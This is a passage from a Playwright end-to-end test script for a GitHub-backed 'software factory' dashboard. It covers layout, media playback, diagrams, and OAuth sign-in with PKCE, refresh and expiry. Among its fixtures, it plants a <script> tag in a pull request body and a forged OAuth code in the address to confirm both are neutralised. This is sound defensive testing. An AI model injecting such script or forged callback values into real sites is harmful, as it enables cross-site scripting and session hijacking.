      await page.waitForTimeout(1200);
      const text = await page.locator("main").innerText();
      check(!looksRaw(text), `audit ${path}: no raw Markdown showing`);
      for (const re of BAD_TEXT) if (re.test(text)) fail(`audit ${path}: shows "${text.match(re)[0]}"`);
      check(!/internal|no JSON|unusable/i.test(text), `audit ${path}: no runner jargon`);
      // Long text wraps: nothing may push the page wider than the window.
      const wide = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      check(wide <= 1, `audit ${path}: nothing runs past the right edge (${wide}px over)`);
    }

    await page.goto(`${base}/runs/?id=run-fin`);
    await page.waitForTimeout(1200);
    const finishedRun = await page.locator("main").innerText();
    check(!/so far/.test(finishedRun), "a run that has a finished record never says it is still going");
    check(/What it cost/.test(finishedRun) && /\$5\.46/.test(finishedRun) && /\$6\.21/.test(finishedRun), "the cost table shows the costs that were measured");
    check(!/unknown/i.test(finishedRun) && !/0 in, 0 out/.test(finishedRun) && !/0 tokens/.test(finishedRun), "and shows no stand-in model or zero tokens for steps nobody measured");
    check(/model and token counts were not recorded/i.test(finishedRun), "and says once that they were not recorded");
    if (shotsDir !== null) await page.screenshot({ path: join(shotsDir, "run-cost-not-recorded.png"), fullPage: true });

    // The tab names the page it is on, and what needs attention.
    await page.goto(`${base}/`);
    await page.waitForFunction(() => /^\(2\) widgets · Briefing/.test(document.title), null, { timeout: 15000 }).catch(() => {});
    check(/^\(2\) widgets · Briefing/.test(await page.title()), `the tab title leads with the count, then the repository and the page (${await page.title()})`);
    await page.goto(`${base}/runs/`);
    await page.waitForFunction(() => /^widgets · Runs/.test(document.title), null, { timeout: 5000 }).catch(() => {});
    check(/^widgets · Runs/.test(await page.title()), `and each page names the repository and itself in its tab (${await page.title()})`);

    // The account menu behaves like a menu.
    await page.goto(`${base}/`);
    const avatar = page.getByRole("button", { name: "Your account and settings" });
    await avatar.click();
    check((await page.getByRole("menu").count()) === 1, "the account menu opens");
    await page.keyboard.press("Escape");
    check((await page.getByRole("menu").count()) === 0, "Escape closes it");
    check(await avatar.evaluate((el) => el === document.activeElement), "and focus goes back to the avatar");
    await avatar.click();
    await page.getByRole("button", { name: /New request/ }).click();
    check((await page.getByRole("menu").count()) === 0, "a header button is not covered by the menu's backdrop");
    await page.keyboard.press("Escape");

    // A wrong address is a page of the site, not a bare error.
    await page.goto(`${base}/no-such-page/`);
    await page.waitForTimeout(600);
    const lost = await page.locator("main").innerText();
    check(/doesn.t exist/.test(lost) && (await page.getByRole("link", { name: "Go to the briefing" }).count()) === 1, "an unknown address gets the site's own 404");
    check((await page.locator('.nav [aria-current="page"]').count()) === 0, "and no nav item is marked current on it");

    // Themes and the phone: nothing spills sideways, and every section can be reached.
    for (const scheme of ["light", "dark"]) {
      await page.emulateMedia({ colorScheme: scheme });
      for (const [w, h] of [[1280, 900], [390, 844]]) {
        await page.setViewportSize({ width: w, height: h });
        for (const path of ["/", "/requests/", "/runs/", "/request/?id=wi-72&tab=pr", "/guardrails/", "/spend/", "/factory/"]) {
          await page.goto(base + path);
          await page.locator("main").first().waitFor();
          await page.waitForTimeout(900);
          const over = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
          check(over <= 1, `${scheme} ${w}px ${path}: no sideways overflow (${over}px)`);
          if (shotsDir !== null) {
            await mkdir(shotsDir, { recursive: true });
            await page.screenshot({ path: join(shotsDir, `audit-${scheme}-${w}-${path === "/" ? "home" : path.replace(/[/?=&]+/g, "-").replace(/^-|-$/g, "")}.png`), fullPage: true });
          }
        }
      }
    }
    await page.setViewportSize({ width: 390, height: 844 });
    await page.goto(`${base}/`);
    await page.waitForTimeout(800);
    for (const label of ["Briefing", "Requests", "Runs", "Guardrails", "Spend", "Factory"]) {
      const link = page.locator(".nav a", { hasText: label });
      await link.scrollIntoViewIfNeeded();
      const box = await link.boundingBox();
      check(box !== null && box.x >= -1 && box.x + box.width <= 391, `phone: the ${label} link can be scrolled to and is on screen`);
    }
    check(seen.pageErrors.length === 0, `audit state: no page errors ${seen.pageErrors.join(" | ")}`);
    await context.close();
  }

  console.log("3e. Proof plays on the dashboard: an MP4 and a WebM through the signed-in loader, factory HTML, an amendment waiting on the owner");
  {
    const now = Date.now();
    const iso = (msAgo) => new Date(now - msAgo).toISOString();
    const H = 3_600_000;
    const put = (obj) => ({ content: Buffer.from(JSON.stringify(obj)).toString("base64"), encoding: "base64", sha: "b".repeat(40) });
    const media = (name) => readFileSync(join(here, "fixtures", name));
    const SHA80 = "e".repeat(40);
    const SHA81 = "f".repeat(40);
    const files = {
      "ledger.json": { schema: "ledger/1", updated_at: iso(60_000), open: [{ work_item: "wi-80", pipeline: "product_work", request_kind: "feature", status: "in_review", pr: 80, source_ref: "#79", created_at: iso(3 * H) }], recent: [], merge_queue: [] },
      "index.json": { schema: "index/1", updated_at: iso(60_000), factory: { runner: "0.4.0", harness: "claude-code" }, metrics: { window_days: 30, runs: 0, merged: 0, automation_rate: 0, spend_usd: 0 }, recent_runs: [] },
      "work-items/wi-80.json": { id: "wi-80", created_at: iso(3 * H), pipeline: "product_work", request_kind: "feature", title: "Show the invoice count", body: null, status: "in_review", pr: 80, parent: null, source: { kind: "issue", ref: "#79", actor: "maya" } },
      "reports/wi-80/acceptance.json": { role: "acceptance", attempt: 1, media_prefix: "reports/wi-80/media", inline: {}, report: { schema: "pr-report/2", summary: [], blocks: [] }, acceptance: { status: "judged", second_reader: { status: "read", asked: [], opinions: [], flags: ["The verifier said this change cannot affect 'Loading screens match the loaded page'. A second reader disagreed: the heading moved. The nightly audit runs this check."] } } },
      "reports/wi-80/briefer.json": {
        role: "briefer", attempt: 1, media_prefix: "reports/wi-80/media", inline: {},
        report: { schema: "pr-report/2", summary: ["s"], blocks: [
          { type: "diagram", title: "Where the count comes from", mermaid: "flowchart TD\n  A[Invoice list] --> B[Count]\n  B --> C[Heading]" },
          // The two diagrams a briefer really wrote: labels that start with a slash, which Mermaid cannot read as they stand.
          { type: "diagram", title: "What happens when a crawl ends", mermaid: "flowchart TD\n  A[Crawl ends: extract_done] --> B[decide_onboarding_next_path_after_crawl]\n  B --> C{Workspace unclaimed?}\n  C -- no --> D[/autopilots]\n  C -- yes --> E{Already waitlisted_at?}\n  E -- yes --> F[/waitlist]\n  E -- no --> G{customer_workspace_waitlist_is_full?}\n  G -- no --> D\n  G -- yes --> H[Stamp waitlisted_at]\n  H --> F" },
          { type: "diagram", title: "How a waitlisted visitor is kept on /waitlist", mermaid: "flowchart LR\n  A[Browser call] --> B[resolve_customer_workspace_for_caller]\n  B -->|waitlisted_at set| C[403 customer_workspace_waitlisted]\n  C --> D[fetchOurRoute fires window event]\n  D --> E[WaitlistRefusalRedirect]\n  E --> F[/waitlist]\n  F --> G[POST /customer-workspaces/waitlist]\n  G --> H[customer_workspace_waitlist_entries]" },
        ], technical: "The heading reads the count from the list.", conceptual: "People see how many invoices they have." },
      },
      "reports/wi-80/verifier.json": {
        role: "verifier", attempt: 1, media_prefix: "reports/wi-80/media", inline: {},
        videos: [{ file: "clip.mp4", seconds: 1, bytes: 5389 }],
        report: { schema: "pr-report/2", summary: ["s"], blocks: [
          { type: "file", file: "clip.mp4", caption: "PASS: the count shows in the heading", poster: "poster.png" },
          { type: "file", file: "clip.webm", caption: "The same journey as WebM" },
        ] },
      },
    };
    const body80 = [
      "## Summary", "", "Adds the count to the heading. H<sub>2</sub>O and x<sup>2</sup>; press <kbd>Enter</kbd>.", "",
      `![The heading](https://github.com/acme/widgets/blob/${SHA80}/reports/wi-80/media/poster.png?raw=true)`, "",
      "<details>", "<summary>Raw gate log</summary>", "", "- static passed", "- tests passed", "", "</details>", "",
      "<script>window.__owned = 1</script>",
    ].join("\n");
    const pr = (n, title, sha, labels, ref, b) => ({ number: n, title, draft: false, state: "open", merged: false, html_url: `https://github.com/acme/widgets/pull/${n}`, created_at: iso(2 * H), updated_at: iso(H), user: { login: "factory[bot]", type: "Bot" }, labels: labels.map((name) => ({ name })), head: { ref, sha }, base: { ref: "main" }, body: b, additions: 4, deletions: 1, changed_files: 1, mergeable_state: "clean" });
    const pr80 = pr(80, "Show the invoice count", SHA80, ["factory:product-work"], "factory/wi-80", body80);
    const pr81 = pr(81, "Amend the factory's sandbox", SHA81, ["factory:sandbox"], "factory/setup-9", "### Key things to focus on\n\n- **What this amendment changes** — adds 1 secret: STRIPE_KEY; adds 1 service; its boot reached renders (main: renders)\n");
    const served = [];
    const handler = (route, url) => {
      const p = url.pathname.replace(/^\/repos\/acme\/widgets\/?/, "");
      const ref = url.searchParams.get("ref");
      if (p === "") return json(route, { permissions: { push: true, admin: true }, default_branch: "main", private: true });
      if (p === "contents/.factory/definition/factory.yaml") return json(route, { content: Buffer.from("schema: factory/1\n").toString("base64"), encoding: "base64", sha: "a".repeat(40) });
      if (p.startsWith("contents/") && (ref === "refs/factory/media" || ref === SHA80)) {
        const name = decodeURIComponent(p).split("/").pop();
        served.push(name);
        const type = name.endsWith(".mp4") ? "video/mp4" : name.endsWith(".webm") ? "video/webm" : "image/png";
        return route.fulfill({ status: 200, contentType: type, body: media(name) });
      }
      if (p.startsWith("contents/")) {
        const file = decodeURIComponent(p.slice("contents/".length));
        return files[file] === undefined ? json(route, { message: "Not Found" }, 404) : json(route, put(files[file]));
      }
      if (p === "pulls/80") return json(route, pr80);
      if (p === "pulls/81") return json(route, pr81);
      if (/^pulls\/\d+\/files$/.test(p)) return json(route, []);
      if (p === "pulls") return json(route, url.searchParams.get("state") === "closed" ? [] : [pr80, pr81]);
      if (p.startsWith("pulls") || p.startsWith("issues")) return json(route, []);
      if (p.startsWith("actions/workflows")) return json(route, { total_count: 0, workflows: [] });
      if (p.startsWith("actions/runs")) return json(route, { total_count: 0, workflow_runs: [] });
      if (p === `commits/${SHA81}/check-runs`) return json(route, { total_count: 1, check_runs: [{ id: 9, name: "factory/policy", status: "completed", conclusion: "action_required", output: { title: "It adds a secret" } }] });
      if (p.includes("check-runs")) return json(route, { total_count: 2, check_runs: [
        { id: 1, name: "factory/gates", status: "completed", conclusion: "success", output: { title: "Passed" } },
        { id: 2, name: "factory/hardening", status: "completed", conclusion: "neutral", output: { title: "Not applicable to product work" } },
      ] });
      if (p.startsWith("git/ref/factory/data")) return json(route, { object: { sha: "d".repeat(40) } });
      if (p.startsWith("git/matching-refs")) return json(route, []);
      if (p.startsWith("collaborators")) return json(route, [{ login: "me", role_name: "admin", permissions: { admin: true, push: true } }]);
      return json(route, { message: "Not Found" }, 404);
    };
    const { page, context, seen } = await open(browser, base, handler);
    await signIn(page, base);
    await page.getByText("The sandbox").first().waitFor({ timeout: 15000 });
    await page.getByText(/adds 1 secret: STRIPE_KEY/).first().waitFor({ timeout: 15000 });
    const home = await page.locator("main").innerText();
    check(/Waits for you/.test(home) && /Approve and merge/.test(home), "the Briefing shows an amendment waiting on the owner, with its actions");

    await page.goto(`${base}/request/?id=wi-80&tab=pr`);
    await page.locator(".film-preview").first().waitFor({ timeout: 15000 });
    await page.locator(".proof-briefed svg").first().waitFor({ timeout: 15000 });
    check(/A second look/.test(await page.locator("main").innerText()) && /the heading moved/.test(await page.locator(".pr-second").innerText()), "a doubt from the second reader is shown, as on the pull request");
    check(/Where the count comes from/.test(await page.locator(".proof-briefed").innerText()), "the proof shows the briefer's diagram, drawn, as the pull request does");
    // Diagrams with labels Mermaid cannot read as written are tidied and drawn, and leave nothing behind on the page.
    await page.waitForFunction(() => document.querySelectorAll(".proof-briefed figure.diagram svg").length >= 3, null, { timeout: 20000 });
    check((await page.locator(".proof-briefed figure.diagram svg").count()) >= 3, "all three diagrams are drawn, including the two with a label that starts with a slash");
    check((await page.locator(".proof-briefed figure.diagram figcaption").count()) === 0, "none of them fell back to showing its source");
    check(!/Syntax error in text|mermaid version/.test(await page.locator("body").innerText()), "Mermaid's own error box is nowhere on the page");
    check((await page.locator("body > div[id^='d']").count()) === 0, "and Mermaid left no stray element at the end of the page");
    check((await page.getByText("Technical breakdown").count()) === 1 && (await page.getByText("Conceptual breakdown").count()) === 1, "and the two longer write-ups are there, folded");
    check((await page.locator(".proof-thumb.video").count()) === 2, "both recordings are drawn as previews that open a viewer");
    check((await page.locator(".proof-thumb.video video").count()) === 0, "and none plays inline in the page");
    const ratios = await page.evaluate(() => [...document.querySelectorAll(".proof-thumb.video")].map((t) => t.getBoundingClientRect().width / t.closest(".evidence").getBoundingClientRect().width));
    check(ratios.every((r) => r > 0.97), `a recording preview is as wide as the text ${JSON.stringify(ratios)}`);
    // One viewer opens at a time: click a preview, read the video it plays, close it with Escape.
    const vids = [];
    const count = await page.locator(".proof-thumb.video").count();
    for (let i = 0; i < count; i++) {
      const thumb = page.locator(".proof-thumb.video").nth(i);
      // Later proof groups start folded; a person opens the group first.
      await thumb.evaluate((el) => { for (let d = el.closest("details"); d !== null; d = d.parentElement?.closest("details") ?? null) d.open = true; });
      if (!(await thumb.isVisible())) {
        const why = await thumb.evaluate((el) => {
          const out = [];
          for (let n = el; n !== null && n !== document.body; n = n.parentElement) {
            const s = getComputedStyle(n);
            const r = n.getBoundingClientRect();
            out.push(`${n.tagName.toLowerCase()}.${[...n.classList].join(".")} display=${s.display} vis=${s.visibility} ${Math.round(r.width)}x${Math.round(r.height)}${n.tagName === "DETAILS" ? ` open=${n.open}` : ""}`);
          }
          return out.join(" < ");
        });
        console.log(`recording preview ${i} is not visible: ${why}`);
      }
      await thumb.click();
      await page.locator('[role="dialog"] video').waitFor({ timeout: 15000 });
      await page.waitForFunction(() => { const v = document.querySelector('[role="dialog"] video'); return v !== null && (v.readyState >= 1 || v.error !== null); }, null, { timeout: 15000 }).catch(() => undefined);
      vids.push(await page.evaluate(() => { const v = document.querySelector('[role="dialog"] video'); return { src: v.currentSrc, ready: v.readyState, error: v.error?.code ?? null, h264: v.canPlayType('video/mp4; codecs="avc1.42E01E"') }; }));
      await page.keyboard.press("Escape");
      await page.locator('[role="dialog"]').waitFor({ state: "detached", timeout: 5000 });
      check(await thumb.evaluate((el) => el === document.activeElement), "closing the viewer puts focus back on the preview");
    }
    const playable = vids.find((v) => v.h264 !== undefined && v.src.startsWith("blob:") && v.error === null && v.ready >= 1);
    check(vids.length === 2 && vids.every((v) => v.src.startsWith("blob:")), `both recordings load as signed-in blobs ${JSON.stringify(vids)}`);
    check(playable !== undefined, `a recording plays in the browser ${JSON.stringify(vids)}`);
    // Chromium builds without the H.264 decoder report MEDIA_ERR_SRC_NOT_SUPPORTED; every other error is a real failure.
    check(vids.every((v) => v.error === null || (v.error === 4 && v.h264 === "")), `no recording fails for any reason but a missing decoder ${JSON.stringify(vids)}`);
    check(served.includes("clip.mp4") && served.includes("clip.webm") && served.includes("poster.png"), `the media came through the signed-in loader (${served.join(", ")})`);

    await page.locator(".prose details").first().waitFor({ state: "attached", timeout: 15000 });
    check((await page.locator(".prose details summary", { hasText: "Raw gate log" }).count()) === 1, "a <details> block in factory text renders as one, with its summary");
    check((await page.locator(".prose sub").count()) >= 1 && (await page.locator(".prose kbd").count()) >= 1, "<sub> and <kbd> render as elements");
    await page.waitForFunction(() => [...document.querySelectorAll(".prose .proof-thumb img")].some((i) => i.naturalWidth > 0), null, { timeout: 15000 }).catch(() => undefined);
    check(await page.evaluate(() => [...document.querySelectorAll(".prose .proof-thumb img")].some((i) => i.naturalWidth > 0)), "a same-repository image in the PR body loads through the signed-in loader");
    check(await page.evaluate(() => window.__owned === undefined && document.querySelectorAll(".prose script").length === 0), "a <script> in factory text stays text");
    const checksText = await page.locator("main").innerText();
    check(/check does not apply to this pull request/.test(checksText), "a check that does not apply is folded away as not applicable");
    const csp = seen.consoleErrors.filter((e) => /Content Security Policy|Refused to/i.test(e));
    check(csp.length === 0, `no media or image is blocked by the security policy ${csp.join(" | ")}`);
    check(seen.pageErrors.length === 0, `proof: no page errors ${seen.pageErrors.join(" | ")}`);
    await context.close();
  }

  console.log("4. A missing permission is named at sign-in");
  {
    const { page, context } = await open(browser, base, emptyFactory({ pulls: 403, "actions/": 403 }));
    await signIn(page, base);
    // Two permissions are missing, and the page names the first with the one
    // thing to do about it (lib/permissions.ts, missingPermissionSentence), not
    // a list: "one read should tell them the one thing to do". The unit test of
    // checkAccess holds that both are found; this holds what a person is shown.
    const problem = page.getByText(/This token is missing the .* permission/);
    await problem.waitFor();
    const said = await problem.innerText();
    check(/Pull requests/.test(said) && /Read and write/.test(said), "names the first missing permission and the level to give it");
    check(!/Issues|Contents/.test(said), "does not name permissions that are fine");
    check((await page.getByText("Waiting on you").count()) === 0, "stays on the sign-in page");
    await context.close();
  }

  console.log("5. A wrong token and a hidden repository");
  {
    const { page, context } = await open(browser, base, (route) => json(route, { message: "Bad credentials" }, 401));
    await signIn(page, base);
    await page.getByText(/refused that token/).waitFor();
    ok("a refused token says so");
    await context.close();
    const b = await open(browser, base, (route) => json(route, { message: "Not Found" }, 404));
    await signIn(b.page, base);
    await b.page.getByText(/cannot see this repository/).waitFor();
    ok("a repository the token cannot see says so");
    await b.context.close();
  }

  console.log("6. A link for another repository");
  {
    const { page, context } = await open(browser, base, emptyFactory());
    await signIn(page, base);
    await page.getByText("Waiting on you").first().waitFor();
    await page.goto(`${base}/?repo=acme/other`);
    await page.getByText(/This link is for/).waitFor();
    ok("offers to switch repositories");
    await context.close();
  }

  console.log("7. Sign in with GitHub");
  {
    const { page, context, seen } = await open(browser, base, emptyFactory({}, { installed: true }));
    const calls = await mockSignInService(page, base);
    await page.goto(`${base}/?repo=acme/widgets`);
    const button = page.getByRole("button", { name: "Sign in with GitHub" });
    await button.waitFor();
    ok("the GitHub button is the main way in");
    check(!(await page.getByPlaceholder("github_pat_…").isVisible()), "the token form is tucked away until asked for");
    await page.getByText("Or use a token").click();
    check(await page.getByPlaceholder("github_pat_…").waitFor({ timeout: 5000 }).then(() => true, () => false), "and opens on request");
    await page.getByText("Or use a token").click();
    await button.click();
    await page.getByText("Waiting on you").first().waitFor();
    ok("one click, and the person is in");
    check(!page.url().includes("code=") && !page.url().includes("state="), "the code is gone from the address bar");
    check(calls.start.length === 1 && calls.exchange.length === 1, "one start and one exchange");
    const challenge = calls.start[0].challenge;
    const verifier = calls.exchange[0].body.code_verifier;
    check(createHash("sha256").update(verifier).digest("base64url") === challenge, "the verifier sent at exchange matches the challenge sent at start (PKCE)");
    check(calls.exchange[0].body.code === "testcode12345" && Object.keys(calls.exchange[0].body).sort().join() === "code,code_verifier", "the exchange carries the code and verifier, nothing else");
    check(calls.exchange[0].origin === base, "the exchange comes from the dashboard's own origin");
    // The sign-in lives in localStorage so every tab of the sitting shares it
    // (lib/session.ts); the trip to GitHub and back keeps its one-time state
    // and verifier in this tab's sessionStorage.
    const stored = await page.evaluate(() => ({ t: localStorage.getItem("bsf.token"), r: localStorage.getItem("bsf.refresh"), e: localStorage.getItem("bsf.expires"), s: sessionStorage.getItem("bsf.oauth.state"), v: sessionStorage.getItem("bsf.oauth.verifier") }));
    check(stored.t?.startsWith("ghu_") && stored.r?.startsWith("ghr_") && Number(stored.e) > Date.now(), "the token, refresh token and expiry are kept for this browser sitting");
    check(stored.s === null && stored.v === null, "the one-time state and verifier are spent");
    await visitAll(page, base, "sso");
    const tokenHosts = [...seen.hosts.keys()].filter((h) => h.endsWith("WITH TOKEN"));
    check(tokenHosts.length === 1 && tokenHosts[0] === "https://api.github.com WITH TOKEN", `the signed-in token went only to api.github.com (${tokenHosts.join(", ")})`);
    check(seen.pageErrors.length === 0 && seen.consoleErrors.length === 0, `sso: no browser errors ${[...seen.pageErrors, ...seen.consoleErrors].join(" | ")}`);
    if (shotsDir !== null) await page.screenshot({ path: join(shotsDir, "sso-signed-in.png") });
    await context.close();
  }

  console.log("7b. Signed in to GitHub, app not installed yet");
  {
    let installed = false;
    const behind = emptyFactory({}, { installed: true });
    const { page, context } = await open(browser, base, (route, url) => (installed ? behind(route, url) : json(route, { message: "Not Found" }, 404)));
    await mockSignInService(page, base);
    await page.goto(`${base}/?repo=acme/widgets`);
    await page.getByRole("button", { name: "Sign in with GitHub" }).click();
    await page.getByText(/cannot see/).waitFor();
    const text = await page.locator("body").innerText();
    check(/Install it on that repository/.test(text), "says to install the app on the repository");
    const href = await page.getByRole("link", { name: "Install the app" }).getAttribute("href");
    check(href === "https://github.com/apps/software-factory-dashboard/installations/new", "links to the app's install page");
    check((await page.getByText("Waiting on you").count()) === 0, "stays on the sign-in page");
    if (shotsDir !== null) await page.screenshot({ path: join(shotsDir, "sso-install.png") });
    installed = true;
    await page.getByRole("button", { name: "Check again" }).click();
    await page.getByText("Waiting on you").first().waitFor();
    ok("after installing, Check again lets the person in without signing in twice");
    await context.close();
  }

  console.log("7c. Declined at GitHub");
  {
    const { page, context } = await open(browser, base, emptyFactory());
    await mockSignInService(page, base, { outcome: "deny" });
    await page.goto(`${base}/?repo=acme/widgets`);
    await page.getByRole("button", { name: "Sign in with GitHub" }).click();
    await page.getByText(/did not give access/).waitFor();
    ok("a refusal at GitHub is explained");
    // The message and the button re-render together: wait for the button rather than reading one instant.
    const again = await page.getByRole("button", { name: "Sign in with GitHub" }).waitFor({ timeout: 5000 }).then(() => true, () => false);
    check(again, "and the button is still there to try again");
    await context.close();
  }

  console.log("7d. An expired GitHub sign-in is renewed");
  {
    const { page, context } = await open(browser, base, emptyFactory({}, { installed: true }));
    const calls = await mockSignInService(page, base);
    await page.addInitScript(() => {
      if (sessionStorage.getItem("bsf.token") !== null) return;
      sessionStorage.setItem("bsf.token", "ghu_" + "o".repeat(30));
      sessionStorage.setItem("bsf.repo", "acme/widgets");
      sessionStorage.setItem("bsf.refresh", "ghr_" + "o".repeat(30));
      sessionStorage.setItem("bsf.expires", String(Date.now() - 60_000));
    });
    await page.goto(`${base}/`);
    await page.getByText("Waiting on you").first().waitFor();
    check(calls.refresh.length === 1 && calls.refresh[0].refresh_token.startsWith("ghr_o"), "the old refresh token was exchanged once, before any request");
    // The sign-in planted in this tab's sessionStorage is the older layout; the
    // page moves it into the shared store, and the renewed pair is written there.
    const stored = await page.evaluate(() => ({ t: localStorage.getItem("bsf.token"), r: localStorage.getItem("bsf.refresh") }));
    check(stored.t?.startsWith("ghu_n") && stored.r?.startsWith("ghr_m"), "the new pair replaced the old one");
    await context.close();
  }

  console.log("7e. A GitHub sign-in that can no longer be renewed");
  {
    const { page, context } = await open(browser, base, emptyFactory());
    await mockSignInService(page, base, { refreshStatus: 400 });
    await page.addInitScript(() => {
      if (sessionStorage.getItem("bsf.token") !== null) return;
      sessionStorage.setItem("bsf.token", "ghu_" + "o".repeat(30));
      sessionStorage.setItem("bsf.repo", "acme/widgets");
      sessionStorage.setItem("bsf.refresh", "ghr_" + "o".repeat(30));
      sessionStorage.setItem("bsf.expires", String(Date.now() - 60_000));
    });
    await page.goto(`${base}/`);
    await page.getByText(/sign-in with GitHub ended/).waitFor();
    ok("says the sign-in ended and offers to sign in again");
    check((await page.evaluate(() => [sessionStorage.getItem("bsf.token"), localStorage.getItem("bsf.token")])).every((v) => v === null), "and nothing stale is left stored");
    await context.close();
  }

  console.log("7f. A planted code is ignored");
  {
    const { page, context } = await open(browser, base, emptyFactory());
    const calls = await mockSignInService(page, base);
    await page.goto(`${base}/?code=planted12345&state=${"x".repeat(32)}`);
    await page.getByText(/did not start from this page/).waitFor();
    check(calls.exchange.length === 0, "nothing was exchanged");
    check(!page.url().includes("planted"), "the planted code is cleared from the address");
    await context.close();
  }
} finally {
  await browser.close();
  server.close();
}

console.log(problems.length === 0 ? "\nAll checks passed." : `\n${problems.length} problem(s):\n- ${problems.join("\n- ")}`);
process.exit(problems.length === 0 ? 0 : 1);
